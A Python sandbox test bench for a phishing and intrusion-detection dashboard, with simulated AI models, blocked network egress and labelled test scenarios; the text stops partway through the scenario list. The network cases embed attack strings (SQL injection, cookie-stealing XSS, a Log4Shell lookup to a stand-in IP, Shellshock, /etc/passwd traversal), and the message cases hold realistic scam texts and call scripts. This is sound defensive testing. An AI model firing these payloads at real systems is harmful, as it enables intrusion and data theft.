"""
PhishGuard SOC — sandbox test bench
===================================
Runs phishguard_soc.py (or soc_dashboard_v3.py) inside an isolated, offline environment
and checks the results against labelled scenarios.

Isolation
  • Network: DNS and outbound sockets are blocked for everything except loopback.
    Geo-IP lookups and AI APIs are answered by a fake internet inside this process.
  • AI: Claude and Gemini are replaced by deterministic simulated models that return
    responses in each provider's real format, so the app's real request-building and
    response-parsing code runs. Faults (timeouts, safety blocks, bad keys…) can be injected.
  • State: training data lives in a temp directory that is deleted afterwards; your real
    phishguard_training.json is never touched. App state is reset between suites.

Usage
  python sandbox.py                         run every suite → sandbox_report.html + sandbox_results.json
  python sandbox.py --suite messages        run one suite (network, security, messages, training, ai, custom)
  python sandbox.py --scenarios my.json     add your own labelled cases (see sandbox_scenarios.example.json)
  python sandbox.py --live-ai               use your real ANTHROPIC_API_KEY / GEMINI_API_KEY
                                            (only those two hosts are reachable)
  python sandbox.py --serve                 open the app in the sandbox for hands-on testing,
                                            preloaded with demo traffic and example scans
  python sandbox.py --target soc_dashboard_v3.py   test the standalone SOC dashboard

Exit code is 1 if any check fails, so it can run in CI.
"""

from __future__ import annotations

import argparse
import hashlib
import html
import importlib.util
import ipaddress
import json
import os
import re
import shutil
import socket
import sys
import tempfile
import threading
import time
from datetime import datetime

import requests

HERE = os.path.dirname(os.path.abspath(__file__))
SIM_KEY = "sandbox-simulated-key"

# ══════════════════════════════════════════════════════════════════════════════
# ISOLATION
# ══════════════════════════════════════════════════════════════════════════════
AI_HOSTS = {"api.anthropic.com", "generativelanguage.googleapis.com"}


def _is_loopback(host: str) -> bool:
    if host in ("localhost", ""):
        return True
    try:
        return ipaddress.ip_address(host.strip("[]")).is_loopback
    except ValueError:
        return False


class EgressGuard:
    """Blocks DNS + outbound sockets to anything but loopback (and AI hosts in live mode)."""

    def __init__(self, live_ai: bool):
        self.allow = AI_HOSTS if live_ai else set()
        self.live_ai = live_ai
        self.blocked: list[str] = []

    def install(self):
        orig_gai, orig_connect = socket.getaddrinfo, socket.socket.connect
        guard = self

        def getaddrinfo(host, *a, **k):
            h = (host.decode() if isinstance(host, bytes) else str(host or "")).lower()
            if _is_loopback(h) or h in guard.allow:
                return orig_gai(host, *a, **k)
            guard.blocked.append(h)
            raise socket.gaierror(f"[sandbox] outbound DNS blocked: {h}")

        def connect(sock, address):
            if isinstance(address, tuple) and not guard.live_ai and not _is_loopback(str(address[0])):
                guard.blocked.append(str(address[0]))
                raise ConnectionRefusedError(f"[sandbox] outbound connection blocked: {address[0]}")
            return orig_connect(sock, address)

        socket.getaddrinfo = getaddrinfo
        socket.socket.connect = connect


class FakeResp:
    def __init__(self, status: int, data: dict):
        self.status_code, self._data = status, data

    def json(self):
        return self._data


FAKE_CITIES = [
    ("Ashburn", "United States", "US", 39.04, -77.49, "Amazon AWS"),
    ("Frankfurt", "Germany", "DE", 50.11, 8.68, "Hetzner Online"),
    ("Moscow", "Russia", "RU", 55.75, 37.62, "Rostelecom"),
    ("Lagos", "Nigeria", "NG", 6.52, 3.38, "MTN Nigeria"),
    ("São Paulo", "Brazil", "BR", -23.55, -46.63, "Vivo"),
    ("Hanoi", "Vietnam", "VN", 21.03, 105.85, "VNPT"),
    ("Chicago", "United States", "US", 41.88, -87.63, "Comcast Cable"),
    ("London", "United Kingdom", "GB", 51.51, -0.13, "BT"),
    ("Singapore", "Singapore", "SG", 1.35, 103.82, "DigitalOcean"),
    ("Karachi", "Pakistan", "PK", 24.86, 67.00, "PTCL"),
]


def fake_geo(ip: str) -> dict:
    city, country, cc, lat, lon, org = FAKE_CITIES[int(hashlib.sha1(ip.encode()).hexdigest(), 16) % len(FAKE_CITIES)]
    return {"ip": ip, "city": city, "country_name": country, "country_code": cc,
            "latitude": lat, "longitude": lon, "org": f"SANDBOX {org}"}


# ── Simulated AI models ───────────────────────────────────────────────────────
MAJOR_DOMAINS = {"google.com", "apple.com", "amazon.com", "paypal.com", "microsoft.com", "chase.com",
                 "github.com", "netflix.com", "usps.com", "irs.gov", "fcps.edu"}
BRAND_WORDS = {"paypal": "paypal.com", "amazon": "amazon.com", "apple": "apple.com", "chase": "chase.com",
               "netflix": "netflix.com", "usps": "usps.com", "irs": "irs.gov", "microsoft": "microsoft.com"}


def _sim_assess(provider: str, system: str, user: str) -> dict:
    """A deterministic stand-in for an LLM. Deliberately different from the rules engine."""
    m = re.search(r"<message[^>]*>(.*)</message>", user, re.S)
    msg = (m.group(1) if m else user).lower()
    sender = (re.search(r"sender:\s*(.*)", msg) or [None, ""])[1].strip()
    hosts = re.findall(r"(?:https?://)?((?:[a-z0-9-]+\.)+[a-z]{2,})(?:/\S*)?", msg)
    domains = {".".join(h.split(".")[-2:]) for h in hosts}
    feats = []

    def f(cond, pts, why):
        if cond:
            feats.append((pts, why))

    f(re.search(r"\b(verify|log ?in|password|ssn|account details|confirm your)\b", msg), 20, "asks you to verify or log in")
    f(re.search(r"\b(pay|fee|balance|gift cards?|wire|bitcoin|crypto|refund)\b", msg), 20, "asks for money or payment details")
    f(re.search(r"\b(today|immediately|within \d+ hours|suspend\w*|locked|final|avoid a)\b", msg), 15, "creates time pressure")
    f(any(d not in MAJOR_DOMAINS for d in domains), 20, "links to an unfamiliar domain")
    f(any(b in msg and BRAND_WORDS[b] not in domains and domains for b in BRAND_WORDS), 20, "brand named but link goes elsewhere")
    f(re.search(r"\breply\b.{0,12}\byes\b", msg), 15, "wants a keyword reply")
    f(re.search(r"wrong number|is this \w+\?", msg) and re.search(r"invest|crypto|returns", msg), 30, "wrong-number opener leading to investing")
    f(re.search(r"\bcall\b", msg) and re.search(r"did not authori[sz]e|unauthori[sz]ed|charge of", msg), 25, "pushes you to call about a charge")
    f(re.search(r"confidential|in a meeting", msg) and "gift card" in msg, 30, "secretive gift-card request")
    # Few-shot wiring check: does the user's confirmed training reach the model?
    confirmed = system.split("User-confirmed examples:")[-1].lower()
    scam_lines = [ln for ln in confirmed.splitlines() if ln.startswith("- scam")]
    digits = re.sub(r"\D", "", sender)
    f(any((len(digits) >= 5 and digits in re.sub(r"\D", "", ln)) or any(d in ln for d in domains) for ln in scam_lines),
      30, "matches an example you confirmed as a scam")

    raw = sum(p for p, _ in feats)
    score = min(100, raw if provider == "Claude" else round(raw * 0.9) + (5 if domains else 0))
    if not feats:
        score = 4 if provider == "Claude" else 7
    verdict = "scam" if score >= 55 else "suspicious" if score >= 30 else "safe"
    why = [w for _, w in sorted(feats, reverse=True)]
    reasoning = (f"Simulated {provider}: " + ("; ".join(why[:3]) + ".") if why
                 else f"Simulated {provider}: nothing unusual for a message like this.")
    return {"score": score, "verdict": verdict, "reasoning": reasoning, "red_flags": why[:4]}


class FakeInternet:
    """Answers the only outbound calls the app makes. Everything else is refused."""

    def __init__(self, live_ai: bool):
        self.live_ai = live_ai
        self.faults: dict[str, str] = {}
        self.latency = 0.0
        self.calls: list[dict] = []
        self.real_get, self.real_post = requests.get, requests.post

    def install(self, mod):
        mod._requests.get = self.get
        mod._requests.post = self.post

    def get(self, url, **kw):
        self.calls.append({"method": "GET", "url": url})
        if "ipapi.co/" in url:
            return FakeResp(200, fake_geo(url.split("ipapi.co/")[1].split("/")[0]))
        raise requests.ConnectionError(f"[sandbox] blocked GET {url}")

    def post(self, url, **kw):
        self.calls.append({"method": "POST", "url": url, "json": kw.get("json"), "headers": kw.get("headers")})
        provider = "Claude" if "api.anthropic.com" in url else "Gemini" if "generativelanguage.googleapis.com" in url else None
        if not provider:
            raise requests.ConnectionError(f"[sandbox] blocked POST {url}")
        if self.live_ai:
            return self.real_post(url, **kw)
        if self.latency:
            time.sleep(self.latency)
        fault = self.faults.get(provider)
        body = kw.get("json") or {}
        if provider == "Claude":
            system, user = body.get("system", ""), body["messages"][0]["content"]
        else:
            system = body["systemInstruction"]["parts"][0]["text"]
            user = body["contents"][0]["parts"][0]["text"]
        if fault == "timeout":
            raise requests.Timeout("[sandbox] simulated timeout")
        if fault == "auth":
            msg = "invalid x-api-key" if provider == "Claude" else "API key not valid. Please pass a valid API key."
            return FakeResp(401 if provider == "Claude" else 400, {"error": {"message": msg}})
        if fault == "404":
            return FakeResp(404, {"error": {"message": f"models/{'sim' if provider == 'Claude' else 'gemini-x'} is not found"}})
        if fault == "rate":
            return FakeResp(429, {"error": {"message": "Rate limit exceeded"}})
        text = json.dumps(_sim_assess(provider, system, user))
        if fault == "garbage":
            text = "I think this is probably a scam, but I can't say for sure."
        if provider == "Claude":
            return FakeResp(200, {"content": [{"type": "text", "text": "```json\n" + text + "\n```"}]})
        if fault == "safety":
            return FakeResp(200, {"promptFeedback": {"blockReason": "SAFETY"}})
        if fault == "empty":
            return FakeResp(200, {"candidates": [{"content": {"parts": []}, "finishReason": "MAX_TOKENS"}]})
        return FakeResp(200, {"candidates": [{"content": {"parts": [
            {"text": "Weighing the signals…", "thought": True}, {"text": text}]}, "finishReason": "STOP"}]})


# ══════════════════════════════════════════════════════════════════════════════
# SCENARIOS
# ══════════════════════════════════════════════════════════════════════════════
CHROME = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/129.0 Safari/537.36"

NETWORK_CASES = [  # label: malicious → expect severity ≥ medium; benign → expect severity ≤ low
    {"name": "Homepage visit", "ip": "192.0.2.88", "path": "/log?page=/", "label": "benign"},
    {"name": "Pricing page from Google search", "ip": "192.0.2.201", "path": "/log?page=/pricing", "referrer": "https://www.google.com/search?q=soc+tools", "label": "benign"},
    {"name": "Search containing 'union' and 'select'", "ip": "192.0.2.88", "path": "/log?q=union+station+select+seats", "label": "benign"},
    {"name": "JSON analytics beacon with 'payload' key", "ip": "192.0.2.201", "method": "POST", "path": "/log", "json": {"payload": {"page": "/docs", "ms": 412}}, "label": "benign"},
    {"name": "Link to example.com", "ip": "192.0.2.88", "path": "/log?site=example.com&ref=newsletter", "label": "benign"},
    {"name": "Internal uptime check (curl)", "ip": "10.0.0.5", "path": "/log?health=1", "ua": "curl/8.5.0", "label": "benign"},
    {"name": "Path /administratorz (not a honeypot)", "ip": "192.0.2.88", "path": "/administratorz", "label": "benign", "status": 404},
    {"name": "SQL injection, URL-encoded", "ip": "198.51.100.33", "path": "/log?id=1%27%20OR%20%271%27%3D%271", "label": "malicious", "tags": ["EXPLOIT"]},
    {"name": "UNION SELECT with sqlmap", "ip": "198.51.100.33", "path": "/log?id=1%20UNION%20SELECT%20username,password%20FROM%20users--", "ua": "sqlmap/1.8.4", "label": "malicious", "tags": ["EXPLOIT", "BOT_AUTOMATION"]},
    {"name": "Reflected XSS, double-encoded", "ip": "203.0.113.24", "path": "/log?q=%253Cscript%253Ealert(document.cookie)", "label": "malicious", "tags": ["EXPLOIT"]},
    {"name": "Log4Shell in User-Agent", "ip": "198.51.100.71", "path": "/log", "ua": "${jndi:ldap://203.0.113.5:1389/a}", "label": "malicious", "tags": ["EXPLOIT"]},
    {"name": "Shellshock in User-Agent", "ip": "198.51.100.71", "path": "/log", "ua": "() { :; }; /bin/bash -c 'id'", "label": "malicious", "tags": ["EXPLOIT"]},
    {"name": "Path traversal to /etc/passwd", "ip": "192.0.2.140", "path": "/log?file=../../../../etc/passwd", "ua": "python-requests/2.32", "label": "malicious", "tags": ["RECONNAISSANCE"]},
    {"name": "WordPress login probe", "ip": "203.0.113.10", "path": "/wp-login.php", "ua": "Mozilla/5.0 (compatible; Nuclei)", "label": "malicious", "tags": ["HONEYPOT"], "status": 404},
    {"name": ".env secrets probe", "ip": "203.0.113.10", "path": "/.env", "label": "malicious", "tags": ["HONEYPOT", "RECONNAISSANCE"], "status": 404},
    {"name": ".git/config probe", "ip": "192.0.2.15", "path": "/.git/config", "ua": "zgrab/0.x", "label": "malicious", "tags": ["HONEYPOT"], "status": 404},
    {"name": "Malware download path", "ip": "192.0.2.15", "path": "/log?download=invoice.pdf.exe", "label": "malicious", "tags": ["MALWARE_DELIVERY"]},
    {"name": "Bulk password export", "ip": "198.51.100.4", "path": "/log?action=export-passwords", "label": "malicious", "tags": ["EXFILTRATION"]},
    {"name": "Phishing-kit path with look-alike brand", "ip": "203.0.113.24", "path": "/log?next=/account-suspended/verify-account&brand=paypa1", "label": "malicious", "tags": ["PHISHING"]},
    {"name": "Card data in POST body", "ip": "203.0.113.57", "method": "POST", "path": "/log", "form": "card=credit card number&cvv=123", "label": "malicious", "tags": ["IDENTITY_THEFT"]},
    {"name": "Referrer from BBB-confirmed scam domain", "ip": "203.0.113.57", "path": "/log?page=/billing", "referrer": "https://harriscollect.payweb360.com/login?consent=true", "label": "malicious", "tags": ["KNOWN_SCAM_IOC"], "pg_only": True},
    {"name": "Look-alike of scam domain (not a match)", "ip": "192.0.2.88", "path": "/log?u=notpayweb360.company", "label": "benign", "pg_only": True},
]

MESSAGE_CASES = [  # label: scam / spam (unwanted) / safe
    # — the 7 built-in real-world examples are added at runtime from the app itself —
    {"name": "Harris & Harris, second victim (Dorothy)", "label": "scam", "mode": "sms", "sender": "69534",
     "body": "Dorothy, Harris&Harris-collects for STATE OF MARYLAND, CCU. Balance: $115.83 To Pay: https://harriscollect.payweb360.com/login?consent=true&logintoken=4B1E77A0-2C6D-4F7B-9E21-77A0C1D2E3F4 or call 855-336-5124 Reply STOP to stop"},
    {"name": "USPS redelivery fee", "label": "scam", "mode": "sms", "sender": "+44 7700 900123",
     "body": "USPS: Your package is on hold due to an incomplete address. Update within 12 hours or it will be returned: https://usps-redelivery.top/track"},
    {"name": "Unpaid toll (E-ZPass style)", "label": "scam", "mode": "sms", "sender": "+1 (626) 555-0187",
     "body": "E-ZPass: You have an unpaid toll balance of $6.99. Pay by 10/09 to avoid a $50 late fee: https://ezpass-tollpay.xyz/pay"},
    {"name": "Bank account locked", "label": "scam", "mode": "sms", "sender": "(800) 555-0134",
     "body": "Chase Alert: Your card has been locked due to unusual activity. Verify now to restore access: https://chase-secure-verify.com"},
    {"name": "Fake Amazon charge, call-back", "label": "scam", "mode": "sms", "sender": "(213) 555-0177",
     "body": "Amazon: A charge of $1,499.99 for iPhone 15 Pro was placed on your account. If you did not authorize this, call 1-888-555-0123 immediately."},
    {"name": "Wrong-number crypto opener", "label": "scam", "mode": "sms", "sender": "(917) 555-0144",
     "body": "Hi, is this Emily? Sorry, wrong number! Since we're talking — I invest in crypto with a mentor and make guaranteed returns of 30% a week. Happy to teach you."},
    {"name": "IRS refund email", "label": "scam", "mode": "email", "sender": "IRS Refunds <refund@irs-gov-refund.com>",
     "subject": "Tax refund pending", "body": "You are eligible for a tax refund of $1,284.50. Verify your identity to claim it: http://irs-gov-refund.com/claim"},
    {"name": "Boss asks for gift cards", "label": "scam", "mode": "email", "sender": "David Chen <david.chen.ceo@gmail.com>",
     "subject": "Quick favor", "body": "Are you available? I need you to purchase 5 Apple gift cards for a client today. Keep this confidential, I'm in a meeting. Scratch the backs and send me the codes."},
    {"name": "Netflix billing on hold", "label": "scam", "mode": "email", "sender": "Netflix <billing@netflix-account-update.com>",
     "subject": "Your membership is on hold", "body": "We couldn't process your payment. Update your payment details within 24 hours to keep watching: http://netflix-account-update.com/billing"},
    # — held-out cases: written before the toll / callback / investment / gift-card rules existed —
    {"name": "Held-out: NC Quick Pass toll", "label": "scam", "mode": "sms", "sender": "+1 (480) 555-0163",
     "body": "NC Quick Pass: Outstanding toll of $4.15. Settle now to avoid penalties: https://ncquickpass-tolls.com/pay"},
    {"name": "Held-out: Microsoft renewal call-back", "label": "scam", "mode": "email", "sender": "Billing Dept <billing@renewal-center-support.com>",
     "subject": "Order #88213 confirmed", "body": "Your account was charged $399.99 for a 3-year software renewal. If you did not make this purchase, call our cancellation desk at +1 (888) 555-0142 within 24 hours."},
    {"name": "Held-out: yoga-friend crypto opener", "label": "scam", "mode": "sms", "sender": "(646) 555-0191",
     "body": "Hi Mark, it's Jenny from yoga! Oh sorry, I think I have the wrong number. Do you trade by any chance? My uncle showed me an AI crypto platform that makes 20% daily."},
    {"name": "Held-out: pastor gift-card request", "label": "scam", "mode": "sms", "sender": "(301) 555-0128",
     "body": "This is Pastor John. Are you free? I need a quick favor, please get 4 Google Play gift cards for a patient in hospital. I'll pay you back. Send pics of the cards."},
    {"name": "Held-out: real E-ZPass low balance", "label": "safe", "mode": "sms", "sender": "73979",
     "body": "E-ZPass Virginia: Your account balance is low. Please log in to your account on the official website to replenish."},
    {"name": "Held-out: Venmo payment", "label": "safe", "mode": "sms", "sender": "86753", "body": "Venmo: You paid Alex Rivera $12.00 for pizza night."},
    {"name": "Held-out: insurance renewal from agent", "label": "safe", "mode": "sms", "sender": "(703) 555-0144",
     "body": "Hi Ali, reminder that your car insurance policy renews on 11/02. Questions? Call me at (703) 555-0144. - Dana, State Farm"},
    {"name": "Held-out: Uber arrival", "label": "safe", "mode": "sms", "sender": "827222", "body": "Your Uber driver, Sam, is arriving in 2 minutes in a gray Toyota Camry."},
    # — fake recruiter impersonating Trailhead Biosystems (reported Oct 20, 2026) and look-alikes that must stay clean —
    {'name': 'Recruiter: Same email, NEW look-alike domain', 'label': 'scam', 'mode': 'email', 'sender': 'HR Services <careers@trailhead-biosystems.net>', 'subject': 'Interview invitation', 'body': 'Dear Ali,\n\nThank you for applying for the Remote IT Specialist position with Trailhead Biosystems. After carefully reviewing your resume we are impressed with your experience, skills and professional background. We believe your qualifications align well with the requirements of the role.\n\nWe would like to invite you to participate in an online interview with our hiring manager. This will provide an opportunity to learn more about your background, organizational expertise, and professional accomplishments. It will also give you the chance to gain further insight into the role, our team, and the culture at Trailhead Biosystems. The job description is attached for your review.\n\nPlease let us know your best availability to connect. We look forward to speaking with you and discussing how your skills and experience may contribute to our team.\n\nBest regards,\n\nSusan Easington\nManager, HR Services\nTrailhead Biosystems'},
    {'name': 'Recruiter: Same email from a Gmail address', 'label': 'scam', 'mode': 'email', 'sender': 'Trailhead HR <trailheadbiosystems.hr@gmail.com>', 'subject': 'Interview invitation', 'body': 'Dear Ali,\n\nThank you for applying for the Remote IT Specialist position with Trailhead Biosystems. After carefully reviewing your resume we are impressed with your experience, skills and professional background. We believe your qualifications align well with the requirements of the role.\n\nWe would like to invite you to participate in an online interview with our hiring manager. This will provide an opportunity to learn more about your background, organizational expertise, and professional accomplishments. It will also give you the chance to gain further insight into the role, our team, and the culture at Trailhead Biosystems. The job description is attached for your review.\n\nPlease let us know your best availability to connect. We look forward to speaking with you and discussing how your skills and experience may contribute to our team.\n\nBest regards,\n\nSusan Easington\nManager, HR Services\nTrailhead Biosystems'},
    {'name': 'Recruiter: Real Trailhead recruiter (trailbio.com)', 'label': 'safe', 'mode': 'email', 'sender': 'Jane Doe <jdoe@trailbio.com>', 'subject': 'Interview: Internal IT role', 'body': 'Hi Ali, thanks for applying to the Internal IT role at Trailhead Biosystems. Our COO would like to meet you on site in Beachwood. Are you free Thursday or Friday afternoon this week? Best, Jane'},
    {'name': 'Recruiter: Trailhead via Greenhouse (legit platform)', 'label': 'safe', 'mode': 'email', 'sender': 'Trailhead Biosystems <no-reply@us.greenhouse-mail.io>', 'subject': 'Your application to Trailhead Biosystems', 'body': 'Hi Ali, thank you for applying to Internal IT at Trailhead Biosystems. We have received your application and will be in touch if your qualifications match our needs.'},
    {'name': 'Recruiter: Other company, ordinary recruiter email', 'label': 'safe', 'mode': 'email', 'sender': 'Maria Lopez <mlopez@deloitte.com>', 'subject': 'Phone screen — Cyber Analyst', 'body': "Hi Ali, thanks for applying to the Cyber Analyst role. After reviewing your resume I'd like to set up a 30-minute phone screen. What times work for you this week?"},
    {'name': 'Recruiter: News email mentioning Trailhead', 'label': 'safe', 'mode': 'email', 'sender': "Crain's Cleveland <newsletter@crainscleveland.com>", 'subject': "Today's headlines", 'body': 'Trailhead Biosystems raises $20 million to expand manufacturing in Beachwood. Read more at https://www.crainscleveland.com/health-care/trailhead-raises-20m'},
    # — phone calls (what the caller said / voicemail transcripts) —
    {'name': "Call: Bank 'fraud department' wants your code", 'label': 'scam', 'mode': 'call', 'sender': '(800) 555-0199', 'body': "Hi, this is the Chase fraud department. We detected suspicious charges on your debit card. To stop them we need to verify it's you. You'll receive a six-digit code by text, please read it back to me so I can cancel the charges."},
    {'name': 'Call: Social Security arrest threat', 'label': 'scam', 'mode': 'call', 'sender': '(202) 555-0147', 'body': 'This is an urgent call from the Social Security Administration. Your social security number has been suspended due to suspicious activity and a warrant will be issued for your arrest. Press 1 to speak to an officer now.'},
    {'name': 'Call: Amazon refund + AnyDesk', 'label': 'scam', 'mode': 'call', 'sender': '(888) 555-0110', 'body': "Hello, I'm calling from Amazon support about the refund for the iPhone order. To process your refund I need you to install AnyDesk on your computer so I can help you log in to your bank. Please don't hang up."},
    {'name': 'Call: Grandparent bail request', 'label': 'scam', 'mode': 'call', 'sender': '(415) 555-0133', 'body': "Grandma, it's me. I was in a car accident and I've been arrested. I need money for bail, please don't tell mom. My lawyer will call you to explain how to send the cash."},
    {'name': "Call: Move savings to a 'safe account'", 'label': 'scam', 'mode': 'call', 'sender': '(301) 555-0170', 'body': 'This is the security department at your bank. Your account has been compromised by hackers. To protect your money you need to transfer your savings to a new safe account today. Keep this confidential, even from bank staff.'},
    {'name': 'Call: IRS wants gift cards', 'label': 'scam', 'mode': 'call', 'sender': '(206) 555-0181', 'body': 'This is officer Smith with the IRS. You owe back taxes and legal action will be taken against you today. To avoid arrest you must pay with Google Play gift cards and read me the numbers.'},
    {'name': "Call: Crypto ATM 'protection' payment", 'label': 'scam', 'mode': 'call', 'sender': '(646) 555-0162', 'body': 'Your bank account was used in a fraud investigation. The federal agent on this case needs you to withdraw cash and deposit it at a bitcoin ATM to protect your funds. Stay on the line while you drive there.'},
    {'name': 'Call: Auto-warranty robocall', 'label': 'spam', 'mode': 'call', 'sender': '(844) 555-0105', 'body': "We've been trying to reach you concerning your car's extended warranty. This is your final notice. Press 1 to speak with a warranty specialist."},
    {'name': 'Call: Real bank fraud-alert voicemail', 'label': 'safe', 'mode': 'call', 'sender': '(800) 935-9935', 'body': 'Hi, this is Chase calling about a recent transaction on your card ending in 4417. Please call us back at the number on the back of your card. We will never ask you for your PIN, password or a one-time code.'},
    {'name': "Call: Doctor's office reminder", 'label': 'safe', 'mode': 'call', 'sender': '(703) 555-0122', 'body': "Hi Ali, this is Dr. Patel's office calling to confirm your appointment Thursday at 10 AM. Please call us back if you need to reschedule. Thank you."},
    {'name': "Call: Friend's voicemail", 'label': 'safe', 'mode': 'call', 'sender': '(571) 555-0190', 'body': "Hey it's Omar, give me a call back when you're free, want to see if you're coming to the game Saturday."},
    {'name': 'Call: Pharmacy pickup', 'label': 'safe', 'mode': 'call', 'sender': '(703) 555-0155', 'body': 'This is CVS pharmacy with a message for Ali. Your prescription is ready for pickup. Press 1 to hear store hours or call us back at your convenience.'},
    {'name': 'Call: Real IT helpdesk callback (your employer)', 'label': 'safe', 'mode': 'call', 'sender': '(703) 555-0100', 'body': "Hi Ali, this is Mark from the IT help desk returning your call about the laptop ticket. I can walk you through the VPN setup when you're free. Call me back at extension 2210."},
    {'name': 'Call: Delivery driver', 'label': 'safe', 'mode': 'call', 'sender': '(240) 555-0144', 'body': "Hi, this is your FedEx driver, I'm outside with a package that needs a signature. I'll come back tomorrow if you're not home."},
    {'name': "Call: Wells Fargo 'verify the passcode we just sent'", 'label': 'scam', 'mode': 'call', 'sender': '(844) 555-0177', 'body': "Hi this is Wells Fargo account protection, we see a Zelle payment of $980 you may not have made. I'm going to send you a passcode, when it arrives just tell me the passcode so I can reverse the transfer."},
    {'name': 'Call: Microsoft virus pop-up callback', 'label': 'scam', 'mode': 'call', 'sender': '(855) 555-0131', 'body': 'Microsoft technical support here, your computer is sending us virus alerts and your files are at risk. I need you to open Quick Assist and give me the code on your screen so I can clean it.'},
    {'name': 'Call: Utility shut-off, pay by Cash App', 'label': 'scam', 'mode': 'call', 'sender': '(410) 555-0119', 'body': 'This is BGE. Your power will be disconnected in 30 minutes for an overdue balance. To avoid disconnection you must pay $412 right now through Cash App to our billing agent.'},
    {'name': "Call: Medicare card 'replacement'", 'label': 'scam', 'mode': 'call', 'sender': '(877) 555-0156', 'body': "Hello this is Medicare, we're issuing new cards and your benefits will be suspended unless you confirm your Medicare number and social security number with me today."},
    {'name': "Call: Kidnapping / 'your son' extortion", 'label': 'scam', 'mode': 'call', 'sender': '(305) 555-0124', 'body': "We have your son. If you want to see him again you will wire five thousand dollars through Western Union in the next hour. Don't call the police and don't hang up."},
    {'name': 'Call: Dentist confirming', 'label': 'safe', 'mode': 'call', 'sender': '(703) 555-0181', 'body': 'Hi, this is Bright Smile Dental confirming your cleaning tomorrow at 9. Call us back if you need to change it.'},
    {'name': 'Call: Bank callback about a dispute you opened', 'label': 'safe', 'mode': 'call', 'sender': '(800) 555-0102', 'body': 'Hi Ali, this is Capital One following up on the dispute you opened last week. The credit has been applied. No action is needed. You can review it in the app.'},
    {'name': 'Call: Recruiter phone screen', 'label': 'safe', 'mode': 'call', 'sender': '(571) 555-0166', 'body': "Hi Ali, this is Priya from Booz Allen recruiting. I'd love to set up a quick phone screen for the security analyst role. Please call me back or reply to my email."},
    {'name': 'Call: Landlord about maintenance', 'label': 'safe', 'mode': 'call', 'sender': '(703) 555-0109', 'body': "Hey Ali, it's Dave the landlord. The plumber is coming Wednesday morning to fix the sink, just a heads up."},
    {'name': 'Call: School closure robocall', 'label': 'safe', 'mode': 'call', 'sender': '(703) 555-0100', 'body': 'This is Fairfax County Public Schools. Due to weather, all schools are closed today. Press 1 to repeat this message.'},
    # — email files (.eml) with headers —
    {'name': 'Email headers: Reply-To points to Gmail', 'label': 'scam', 'mode': 'email', 'sender': 'Payroll <payroll@acme-corp.com>', 'subject': 'Direct deposit update', 'body': 'Please confirm your direct deposit details by replying to this email today.', 'headers': {'reply_to': 'acme.payroll.dept@gmail.com'}},
    {'name': 'Email headers: Fails SPF, DKIM and DMARC', 'label': 'scam', 'mode': 'email', 'sender': 'PayPal <service@paypal.com>', 'subject': 'Your account is limited', 'body': 'We noticed unusual activity. Verify your account at the link below.', 'headers': {'auth': 'mx.google.com; spf=fail smtp.mailfrom=paypal.com; dkim=fail header.d=paypal.com; dmarc=fail (p=REJECT) header.from=paypal.com'}},
    {'name': 'Email headers: Trailhead form receipt (genuine)', 'label': 'safe', 'mode': 'email', 'sender': 'Trailhead Biosystems <hello@trailbio.com>', 'subject': 'Trailhead Biosystems Form Submission', 'body': "Hello Jordan Lee, Thank you for filling out the Trailhead Biosystems online contact form. We've opened a ticket for you to track our team's progress on your request.", 'headers': {'reply_to': 'hello@trailbio.com', 'auth': 'mx.google.com; spf=pass smtp.mailfrom=trailbio.com; dkim=pass header.i=@trailbio.com; dmarc=pass header.from=trailbio.com'}},
    {'name': 'Email headers: Newsletter sent via an email service (genuine)', 'label': 'safe', 'mode': 'email', 'sender': 'The Verge <newsletter@theverge.com>', 'subject': "Today's top stories", 'body': "Here are today's top stories from The Verge.", 'headers': {'reply_to': 'newsletter@theverge.com', 'auth': 'spf=pass smtp.mailfrom=bounce.sendgrid.net; dkim=pass header.d=theverge.com; dmarc=pass'}},
    # — other languages (Spanish, Urdu, Roman Urdu, Hindi, Arabic, French, Portuguese) —
    {'name': 'Language: Spanish bank-block OTP', 'label': 'scam', 'mode': 'sms', 'sender': '+52 55 1234 5678', 'body': 'Su cuenta bancaria ha sido bloqueada. Para reactivarla, comparta el código que le enviamos por SMS. Urgente.'},
    {'name': 'Language: Urdu BISP 8171 aid fee', 'label': 'scam', 'mode': 'sms', 'sender': '8171', 'body': 'مبارک ہو! آپ کو بینظیر انکم سپورٹ پروگرام کی طرف سے 25000 روپے کی امدادی رقم ملی ہے۔ رقم وصول کرنے کے لیے 500 روپے فیس جمع کرائیں۔'},
    {'name': 'Language: Hindi KYC account block', 'label': 'scam', 'mode': 'sms', 'sender': 'VK-SBIINB', 'body': 'प्रिय ग्राहक, आपका खाता आज बंद कर दिया जाएगा। तुरंत केवाईसी अपडेट करने के लिए इस लिंक पर क्लिक करें http://sbi-kyc-update.in'},
    {'name': 'Language: Roman Urdu bank caller wants code', 'label': 'scam', 'mode': 'call', 'sender': '+92 300 1234567', 'body': 'Assalam o alaikum, main bank se baat kar raha hoon. Aap ka account block ho gaya hai, foran apne mobile par aaya hua code bata dein.'},
    {'name': 'Language: Spanish family dinner', 'label': 'safe', 'mode': 'sms', 'sender': 'Mamá', 'body': 'Hola mamá, ¿vamos a cenar el domingo en casa de la abuela? Te quiero.'},
    {'name': 'Language: Urdu message to mom', 'label': 'safe', 'mode': 'sms', 'sender': 'Ammi', 'body': 'امی جان، میں شام کو گھر آؤں گا۔ کھانے میں کیا بنا رہی ہیں؟'},
    {'name': 'Language: Hindi cricket plans', 'label': 'safe', 'mode': 'sms', 'sender': 'Rahul', 'body': 'भाई कल मैच देखने चलोगे? मैं टिकट बुक कर दूंगा।'},
    {'name': 'Language: Spanish grandparent scam call', 'label': 'scam', 'mode': 'call', 'sender': '+1 202 555 0100', 'body': 'Hola, soy yo, tu nieto. Tuve un accidente y estoy en la cárcel, necesito dinero para la fianza, por favor no le digas a nadie.'},
    {'name': 'Language (held-out) 1: Correos: su paquete está retenido. Pague', 'label': 'scam', 'mode': 'sms', 'sender': '+34 611 223 344', 'subject': '', 'body': 'Correos: su paquete está retenido. Pague 1,99 EUR de tasas de aduana aquí: https://correos-envio.info/pago'},
    {'name': 'Language (held-out) 2: BBVA: Hemos detectado un acceso no autor', 'label': 'scam', 'mode': 'sms', 'sender': 'BBVA', 'subject': '', 'body': 'BBVA: Hemos detectado un acceso no autorizado. Su tarjeta ha sido suspendida. Verifique sus datos en el siguiente enlace.'},
